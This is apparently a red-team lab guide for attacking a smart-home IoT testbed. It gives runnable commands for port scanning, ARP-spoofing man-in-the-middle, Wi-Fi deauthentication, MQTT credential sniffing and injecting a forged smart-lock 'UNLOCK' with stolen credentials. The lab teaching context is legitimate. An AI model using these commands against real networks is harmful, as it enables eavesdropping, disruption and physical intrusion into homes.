> [!WARNING] Legal & Ethical Disclaimer These operations are conducted in a strictly controlled, isolated lab environment at IAET. Unauthorized use of these tools against the networks without explicit permission is illegal and unethical

## 1. Offensive Methodology

Our Red Team approach follows the **Cyber Kill Chain**:

1. **Reconnaissance:** Identifying active IoT nodes and open ports.
    
2. **Exploitation:** Intercepting traffic or forcing disconnections.
    
3. **Exfiltration/Control:** Sniffing sensitive MQTT payloads or injecting unauthorized commands.
---
## 2. Reconnaissance & Enumeration

Before attacking, we must map the target's "Attack Surface."
#### **Tool: Nmap (Network Mapper)**

- **Technical Role:** Identifying the IP addresses, OS versions, and open service ports of the smart home hub and sensors.
- Execution:
	```bash
	# Stealth SYN Scan to identify open ports (MQTT, HTTP, SSH)
	sudo nmap -sS -T4 192.168.20.0/24
	```
- What we look for: 
	- Port 1883: Unencrypted MQTT.
	- Port 90/443: Web interface for Home Assistant.
	- Port 22: SSH access (Target for out Honeypot later).
---
## 3. Layer 2 Attacks: Manipulating Local Traffic
#### **Tool: Bettercap (The Swiss Army Knife for MITM)**

- **Technical Role:** Executing **ARP Cache Poisoning**. We trick the ESP32 into sending its data to the Attacker's MAC address instead of the Router.
- Execution: 
	```bash
	# Start bettercap on the wireless interface
	sudo bettercap -iface wlan0

	# Inside bettercap, start ARP spoofing
	set arp.spoof.targets 192.168.20.5  # The ESP32 IP
	arp.spoof on
	```
	Technical Logic: By poisoning the ARP table, we position ourselves as a "Man-in-the-Middle" (MITM) at the Data Link Layer.
---
## 4. Layer 2 Attacks: Wireless Denial of Service (DoS)
#### **Tool: Aireplay-ng (from Aircrack-ng Suite)**

- **Technical Role:** Forcing a smart device to disconnect from the Wi-Fi network.
    
- **Execution:**
	```bash
	# Send 10 deauthentication frames to a specific smart camera
sudo aireplay-ng --deauth 10 -a [Router_MAC] -c [Camera_MAC] wlan0mon
	```
- **Technical Logic:** We exploit the 802.11 management frames. Because these frames are often unencrypted, the device accepts the "Deauth" command as legitimate and drops the connection.
---
## 5. Layer 7 Attacks: Protocol Sniffing & Injection
#### **Tool: Wireshark / TShark**

- **Technical Role:** Analyzing the intercepted traffic from the Bettercap MITM attack.
    
- **Execution:** Filter by `mqtt` in Wireshark.
    
- **What we look for:**
    
    - **Plaintext Payloads:** We can see the exact JSON data, such as `{"status": "unlocked"}`.
        
    - **Credential Sniffing:** Capturing the username and password used to connect to the MQTT Broker.
#### **Tool: Mosquitto_pub (Command Injection)**

- **Technical Role:** Once we have the credentials, we act as a "Rogue Node" to send fake commands.
    
- **Execution:**
	```bash
	# Sending a fake 'Unlock' command to the smart lock topic
mosquitto_pub -h 192.168.20.1 -t "home/lock/set" -m "UNLOCK" -u "stolen_user" -P "stolen_pass"
	```
---
